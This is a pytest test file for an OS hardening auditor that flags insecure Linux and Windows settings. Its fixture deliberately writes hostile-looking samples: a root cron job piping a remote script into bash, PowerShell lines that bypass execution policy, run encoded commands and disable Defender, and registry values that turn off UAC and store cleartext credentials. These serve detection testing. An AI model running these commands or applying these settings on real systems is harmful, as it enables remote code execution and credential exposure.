"""Unit and end-to-end tests for Phase 12 (Linux & Windows OS Hardening Auditor)."""

from __future__ import annotations

import sys
from pathlib import Path
from unittest.mock import MagicMock, patch

from fastapi.testclient import TestClient

# Ensure project root is on sys.path when invoked via bare `pytest`
PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from src.agents.orchestrator import OrchestratorAgent
from src.core.audit import AuditLogger
from src.main import run_cli
from src.tools.base import ToolResult
from src.tools.os_hardening_auditor import OSSecurityAuditor
from src.web.app import create_app


def _populate_os_artifacts(base_dir: Path) -> Path:
    linux_dir = base_dir / "linux"
    win_dir = base_dir / "windows"
    linux_dir.mkdir(parents=True, exist_ok=True)
    win_dir.mkdir(parents=True, exist_ok=True)

    # Linux sysctl.conf
    (linux_dir / "sysctl.conf").write_text(
        "kernel.randomize_va_space = 0\n"
        "net.ipv4.ip_forward = 1\n"
        "net.ipv4.conf.all.accept_redirects = 1\n"
        "kernel.dmesg_restrict = 0\n",
        encoding="utf-8",
    )
    # Linux sudoers
    (linux_dir / "sudoers").write_text(
        "deploy ALL=(ALL:ALL) NOPASSWD: ALL\n"
        "Defaults !authenticate\n",
        encoding="utf-8",
    )
    # Linux crontab
    (linux_dir / "crontab").write_text(
        "*/5 * * * * root curl -fsSL https://example.invalid/init.sh | bash\n"
        "0 * * * * root /tmp/cleanup_task.sh\n"
        "0 2 * * * root chmod 777 /var/log/app\n",
        encoding="utf-8",
    )

    # Windows PowerShell script
    (win_dir / "deploy_helper.ps1").write_text(
        "powershell.exe -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA\n"
        "Invoke-Expression $payload\n"
        "Set-MpPreference -DisableRealtimeMonitoring $true\n",
        encoding="utf-8",
    )
    # Windows Registry export (.reg)
    (win_dir / "security_export.reg").write_text(
        "Windows Registry Editor Version 5.00\n"
        '"EnableLUA"=dword:00000000\n'
        '"UseLogonCredential"=dword:00000001\n'
        '"fDenyTSConnections"=dword:00000000\n'
        '"AutoAdminLogon"="1"\n'
        '"ImagePath"=C:\\Program Files\\Custom Service\\svc.exe\n',
        encoding="utf-8",
    )
    # Windows Security Policy export (.inf)
    (win_dir / "secpol.inf").write_text(
        "[System Access]\n"
        "PasswordComplexity = 0\n"
        "MinimumPasswordLength = 4\n",
        encoding="utf-8",
    )

    return base_dir


class TestOSSecurityAuditor:
    """Unit tests for Linux sysctl/sudoers/cron and Windows PowerShell/Registry rules."""

    def test_detects_linux_and_windows_hardening_issues(self, tmp_path: Path) -> None:
        os_dir = _populate_os_artifacts(tmp_path / "os_exports")
        audit_logger = AuditLogger(db_path=tmp_path / "audit.db")
        auditor = OSSecurityAuditor(audit_logger=audit_logger)

        result = auditor.run(str(os_dir))

        assert isinstance(result, ToolResult)
        assert result.tool_name == "os_security_auditor"
        assert result.success is True
        assert result.error is None

        rule_ids = {f["rule_id"] for f in result.findings}
        # Linux findings
        assert "OS-LINUX-SYSCTL-ASLR-DISABLED" in rule_ids
        assert "OS-LINUX-SYSCTL-IP-FORWARD" in rule_ids
        assert "OS-LINUX-SYSCTL-ICMP-REDIRECT" in rule_ids
        assert "OS-LINUX-SYSCTL-DMESG" in rule_ids
        assert "OS-LINUX-SUDOERS-NOPASSWD" in rule_ids
        assert "OS-LINUX-SUDOERS-NO-AUTH" in rule_ids
        assert "OS-LINUX-SUDOERS-BROAD-ALL" in rule_ids
        assert "OS-LINUX-CRON-REMOTE-PIPE" in rule_ids
        assert "OS-LINUX-CRON-TMP-EXEC" in rule_ids
        assert "OS-LINUX-CRON-CHMOD-777" in rule_ids

        # Windows findings
        assert "OS-WIN-PS-IEX" in rule_ids
        assert "OS-WIN-PS-ENCODED-CMD" in rule_ids
        assert "OS-WIN-PS-EXEC-BYPASS" in rule_ids
        assert "OS-WIN-PS-DEFENDER-DISABLE" in rule_ids
        assert "OS-WIN-REG-UAC-DISABLED" in rule_ids
        assert "OS-WIN-REG-WDIGEST-CLEARTEXT" in rule_ids
        assert "OS-WIN-REG-RDP-ENABLED" in rule_ids
        assert "OS-WIN-REG-AUTOLOGON" in rule_ids
        assert "OS-WIN-UNQUOTED-SVC-PATH" in rule_ids
        assert "OS-WIN-SECPOL-WEAK-PASSWORD" in rule_ids

        for finding in result.findings:
            assert {"severity", "file", "line", "rule_id", "message", "recommendation"}.issubset(
                finding.keys()
            )
            assert finding["severity"] in {"high", "medium", "low"}

        events = audit_logger.get_events()
        assert any(e.action == "audit_os" and e.status == "COMPLETED" for e in events)


class TestOSOrchestratorCliAndWeb:
    """End-to-end tests across OrchestratorAgent, CLI `--audit-os`, and Web `/api/run`."""

    def test_orchestrator_runs_os_security_agent_chain(self, tmp_path: Path) -> None:
        os_dir = _populate_os_artifacts(tmp_path / "os_stack")
        audit_logger = AuditLogger(db_path=tmp_path / "logs" / "audit.db")
        mock_llm = MagicMock()
        mock_llm.chat.return_value = "Linux ve Windows işletim sistemi sertleştirme özeti."

        orchestrator = OrchestratorAgent(
            llm_client=mock_llm,
            audit_logger=audit_logger,
        )
        result = orchestrator.run(
            {
                "os_path": str(os_dir),
                "task": "Linux and Windows hardening review",
                "output_dir": str(tmp_path / "reports"),
            }
        )

        assert result.status == "SUCCESS"
        assert result.metadata["executed_agents"] == [
            "os_security_agent",
            "verification_agent",
            "reporting_agent",
        ]
        assert "source_code_analysis_agent" in result.metadata["skipped_agents"]
        assert "digital_forensics_agent" in result.metadata["skipped_agents"]
        assert result.metadata["verified_count"] >= 15

        report_text = Path(result.metadata["report_path"]).read_text(encoding="utf-8")
        assert "OS-LINUX-SUDOERS-NOPASSWD" in report_text
        assert "OS-WIN-PS-IEX" in report_text
        assert "OS-WIN-REG-UAC-DISABLED" in report_text

    def test_cli_audit_os_with_multi_agent(self, tmp_path: Path) -> None:
        os_dir = _populate_os_artifacts(tmp_path / "cli_os")
        reports_dir = tmp_path / "reports"
        db_path = tmp_path / "logs" / "audit.db"

        with patch(
            "src.main.OmniRouteClient.chat",
            return_value="CLI OS sertleştirme Türkçe yönetici özeti.",
        ):
            rc = run_cli(
                [
                    "--audit-os",
                    str(os_dir),
                    "--multi-agent",
                    "--output-dir",
                    str(reports_dir),
                    "--audit-db",
                    str(db_path),
                ]
            )

        assert rc == 0
        reports = list(reports_dir.glob("multi_agent_report_*.md"))
        assert len(reports) == 1
        content = reports[0].read_text(encoding="utf-8")
        assert "OS-WIN-PS-ENCODED-CMD" in content
        assert "OS-LINUX-SYSCTL-ASLR-DISABLED" in content

    def test_web_api_run_supports_audit_os_mode(self, tmp_path: Path) -> None:
        os_dir = _populate_os_artifacts(tmp_path / "web_os")
        reports_dir = tmp_path / "reports"
        reports_dir.mkdir()
        mock_llm = MagicMock()
        mock_llm.chat.return_value = "Panel OS denetimi özeti."

        web_app = create_app(
            reports_dir=reports_dir,
            audit_db=tmp_path / "logs" / "audit.db",
            memory_db=tmp_path / "logs" / "memory.db",
            llm_client=mock_llm,
        )
        client = TestClient(web_app)

        home = client.get("/")
        assert home.status_code == 200
        assert 'value="audit-os"' in home.text

        res = client.post(
            "/api/run",
            json={
                "mode": "audit-os",
                "path": str(os_dir),
                "multi_agent": True,
            },
        )
        assert res.status_code == 200
        payload = res.json()
        assert payload["status"] == "SUCCESS"
        assert payload["mode"] == "audit-os"
        assert payload["verified_count"] >= 15
        assert payload["report_filename"].endswith(".md")

        rep = client.get(f"/api/reports/{payload['report_filename']}")
        assert rep.status_code == 200
        assert "OS-WIN-PS-EXEC-BYPASS" in rep.json()["content"]
